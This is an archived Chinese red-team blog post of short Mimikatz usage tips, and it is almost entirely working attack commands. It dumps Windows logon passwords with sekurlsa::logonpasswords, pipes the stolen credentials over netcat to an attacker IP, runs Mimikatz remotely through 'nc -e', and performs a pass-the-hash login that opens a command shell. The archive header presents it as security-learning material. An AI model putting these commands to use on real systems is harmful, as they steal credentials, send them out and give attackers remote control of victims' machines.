---
title: Mimikatz 使用Tips
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Tips_of_Mimikatz.html
published_at: '2015-10-10'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- mimikatz
summary: Mimikatz 使用Tips1.记录 Mimikatz输出：1C:\>mimikatz.exe ""privilege::debug"" ""log sekurlsa::logonpasswords full"" exit
  && dir 2.将输出导入到本地文件：1C:\>mimikatz.exe ""privile...
license: 版权归原作者所有
content_hash: sha256:ff733691569b22b49ab1061403b2e0fb79161bd64e31555e68d8d25fb47beec0
---

> **原文标题**：Mimikatz 使用Tips
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Tips_of_Mimikatz.html>
> **发布日期**：2015-10-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 1.记录 Mimikatz输出：

```awk
C:\>mimikatz.exe ""privilege::debug"" ""log sekurlsa::logonpasswords full"" exit && dir
```

## 2.将输出导入到本地文件：

```awk
C:\>mimikatz.exe ""privilege::debug"" ""sekurlsa::logonpasswords full"" exit >> log.txt
```

## 3.将输出传输到远程机器：

Attacker执行:

```avrasm
E:\>nc -lvp 4444
```

Victim执行:

```awk
C:\>mimikatz.exe ""privilege::debug"" ""sekurlsa::logonpasswords full"" exit | nc.exe -vv 192.168.52.1 4444
```

> 192.168.52.1 为Attacker IP

## 4.通过nc远程执行Mimikatz：

Victim执行:

```avrasm
C:\>nc -lvp 443
```

Attacker执行:

```css
E:\>nc.exe -vv 192.168.52.128 443 -e mimikatz.exe
```

> 192.168.52.128 为Victim IP

## 5.hash传递

```groovy
Privilege::debug
sekurlsa::pth /domain:xxxx /user:xxxxx /ntlm:xxxxxx
```

之后会弹出cmd。
